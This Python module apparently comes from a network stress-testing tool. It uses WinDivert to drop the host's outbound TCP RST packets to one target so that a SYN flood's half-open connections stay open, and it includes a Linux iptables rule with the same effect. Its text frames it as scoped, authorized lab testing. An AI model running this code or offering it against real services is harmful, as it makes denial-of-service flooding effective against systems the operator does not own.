"""Outbound-RST suppressor for SYN raw mode (Windows, WinDivert via pydivert).

Why this exists
---------------
The SYN raw engine (``stress.engines.syn_flood`` with ``protocol="SYN"``) sends
half-open SYNs from the host's REAL source IP — no spoofing, per project policy §9.
The target answers SYN-ACK, and the local Windows TCP stack, having no matching
socket, replies RST. That RST frees the target's half-open slot and neutralises the
flood. This helper intercepts and **drops** those outbound RSTs so the half-open
connections persist for the duration of an *authorized* test.

It is scoped to a single target IP[:port], so it never touches the host's other
connections — it will refuse to drop ALL outbound RST.

Requirements
------------
* Windows + ``pip install pydivert`` (bundles the WinDivert driver)
* **Administrator** rights (WinDivert loads a kernel driver)

On a Linux sender use the kernel firewall instead::

    iptables -A OUTPUT -p tcp --tcp-flags RST RST -j DROP

Standalone usage (run alongside the GUI, as Administrator)::

    python -m stress.net.rst_drop --target 192.168.1.10 --port 80
"""

import logging
import threading

log = logging.getLogger(__name__)

_PYDIVERT_HINT = (
    "RST suppression needs pydivert (WinDivert) and Administrator rights.\n"
    "  1) pip install pydivert\n"
    "  2) Run this as Administrator (Windows only).\n"
    "On a Linux sender use instead:\n"
    "  iptables -A OUTPUT -p tcp --tcp-flags RST RST -j DROP"
)


def _ensure_pydivert():
    """Return the pydivert module or raise a helpful RuntimeError."""
    try:
        import pydivert  # noqa: F401
    except Exception as exc:  # ImportError or driver/load failure
        raise RuntimeError(_PYDIVERT_HINT) from exc
    return pydivert


def build_filter(target_ip: str, target_port: int | None = None) -> str:
    """WinDivert filter matching only OUR outbound RST to the flood target.

    Scoped by destination address (and port when given) so unrelated RSTs — the
    host's normal connection teardowns — are left untouched.
    """
    if not target_ip:
        raise ValueError("target_ip is required (refusing to drop ALL outbound RST)")
    flt = f"outbound and tcp.Rst and ip.DstAddr == {target_ip}"
    if target_port:
        flt += f" and tcp.DstPort == {int(target_port)}"
    return flt


class RstSuppressor:
    """Drop outbound RST to ``target_ip[:target_port]`` while active.

    Use as a context manager::

        with RstSuppressor("192.168.1.10", 80):
            ...run the SYN flood...
    """

    def __init__(self, target_ip: str, target_port: int | None = None) -> None:
        self._filter = build_filter(target_ip, target_port)
        self._pydivert = _ensure_pydivert()
        self._handle = None
        self._thread: threading.Thread | None = None
        self._stop = threading.Event()
        self._dropped = 0

    # ------------------------------------------------------------------
    # Context manager
    # ------------------------------------------------------------------

    def __enter__(self) -> "RstSuppressor":
        self.start()
        return self

    def __exit__(self, *exc) -> None:
        self.stop()

    # ------------------------------------------------------------------
    # Lifecycle
    # ------------------------------------------------------------------

    def start(self) -> None:
        self._handle = self._pydivert.WinDivert(self._filter)
        self._handle.open()
        self._stop.clear()
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()
        log.info("RstSuppressor active: %s", self._filter)

    def _loop(self) -> None:
        # recv() blocks; close() in stop() breaks it. A received packet that we do
        # NOT re-inject (no .send()) is dropped — exactly what we want for the RSTs.
        try:
            while not self._stop.is_set():
                try:
                    self._handle.recv()
                    self._dropped += 1
                except Exception as exc:
                    if not self._stop.is_set():
                        log.debug("RstSuppressor recv ended: %s", exc)
                    break
        finally:
            log.info("RstSuppressor dropped %d RST packet(s)", self._dropped)

    def stop(self) -> None:
        self._stop.set()
        if self._handle is not None:
            try:
                self._handle.close()
            except Exception:
                pass
        if self._thread is not None:
            self._thread.join(timeout=2)

    @property
    def dropped(self) -> int:
        return self._dropped


def main(argv=None) -> None:
    import argparse
    import time

    p = argparse.ArgumentParser(
        description=(
            "Drop outbound RST to a target so half-open SYN floods persist "
            "(Windows / WinDivert). Authorized lab use only — scoped to one target."
        )
    )
    p.add_argument("--target", required=True, help="Target IP you are authorized to test")
    p.add_argument("--port", type=int, default=None, help="Target port (recommended)")
    args = p.parse_args(argv)

    logging.basicConfig(
        level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s"
    )

    scope = args.target + (f":{args.port}" if args.port else "")
    print(f"> Suppressing outbound RST to {scope}  (Ctrl+C to stop)")
    sup = None
    try:
        with RstSuppressor(args.target, args.port) as sup:
            while True:
                time.sleep(0.5)
    except KeyboardInterrupt:
        dropped = sup.dropped if sup else 0
        print(f"\n> Stopped. Dropped {dropped} RST packet(s).")
    except RuntimeError as exc:
        print(f"> {exc}")
        raise SystemExit(1)


if __name__ == "__main__":
    main()
